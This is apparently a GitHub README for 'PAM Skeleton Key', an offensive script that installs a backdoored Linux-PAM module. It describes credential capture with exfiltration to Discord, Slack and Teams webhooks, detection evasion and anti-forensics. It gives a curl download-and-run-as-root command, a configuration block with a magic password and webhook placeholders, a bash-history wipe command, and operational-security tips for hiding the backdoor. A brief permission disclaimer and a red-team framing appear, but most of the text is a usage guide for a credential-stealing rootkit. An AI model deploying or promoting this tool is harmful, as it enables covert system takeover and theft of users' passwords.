<div align="center">
<a href="https://blackhillsinfosec.com"><img width="15%" src="https://github.com/her3ticAVI/PAMSkeletonKey/blob/master/SkeletonKey.png" alt="Skyrim Key!" /></a>

# `PAM Skeleton Key`    
This advanced script crafts a near-undetectable backdoor for Linux-PAM (Pluggable Authentication Modules). It provides a stealthy skeleton key for privilege escalation, lateral movement, and persistence.
<hr>

<div align="left">

## Features
- Compiles and injects an evil PAM module completely in-memory
- Captures user credentials and exfiltrates them over Discord, Slack, and Teams webhooks
- Conceals itself by removing suspicious entries from PAM configs and locking down /etc/shadow
- Evades common file scanning, process listing, and network traffic analysis techniques 
- Cleans up after itself, leaving minimal forensic evidence
- Extensively tested on modern Debian, Ubuntu, and Kali Linux distributions

## Usage
> Warning: Messing with PAM can render a system unbootable if done incorrectly. Have a backup plan. Only use this tool on systems you own or have explicit permission to test.

Download and run the script (as root):
```sh
curl -sO https://raw.githubusercontent.com/her3ticAVI/linux-pam-backdoor/master/pam_backdoor.sh
sudo chmod +x pam_backdoor.sh  
sudo ./pam_backdoor.sh
```

Set your webhook URLs and backdoor password at the top of the script:  
```sh
MAGIC_PASSWORD="31337"
DISCORD_WEBHOOK="https://discord.com/api/webhooks/xxxxx/yyyyy"  
SLACK_WEBHOOK="https://hooks.slack.com/services/xxxxx/yyyyy/zzzzz"
TEAMS_WEBHOOK="https://company.webhook.office.com/webhookb2/xxxxx/IncomingWebhook/yyyyy/zzzzz"  
```

Once installed, any login attempt with the magic password will bypass authentication and grant access. All other passwords will be captured and sent to your webhooks for collection.

To remove the rootkit and restore the original PAM config:
```sh
sudo ./pam_backdoor.sh --remove  
```

Always clear bash history after use:  
```sh 
cat /dev/null > ~/.bash_history && history -c
```

## Operational Security
- Only download the script over HTTPS to avoid leaving plaintext artifacts
- Customize the variable names to avoid $grep detection
- Use webhook URLs that blend into normal traffic (Slack, Teams, Discord, etc.)  
- Minimize how long the backdoor stays installed on target systems
- Consider modifying the script to read sensitive strings from a separate file and wipe it after install
- Change the magic password between each use

With a bit of care and planning, this skeleton key provides a powerful on-demand foothold for offensive security testing and red team engagements. Wield it wisely!  

## Credits
Original module by Segmentation Fault: 
- https://github.com/segmentati0nf4ult/linux-pam-backdoor

Improvements by Heretic:
- In-memory compilation and loading of shared object
- Exfiltration over trusted webhook providers  
- Additional anti-forensics and detection evasion

<div align="center">  
Happy Hacking! - The Heretic
</div>
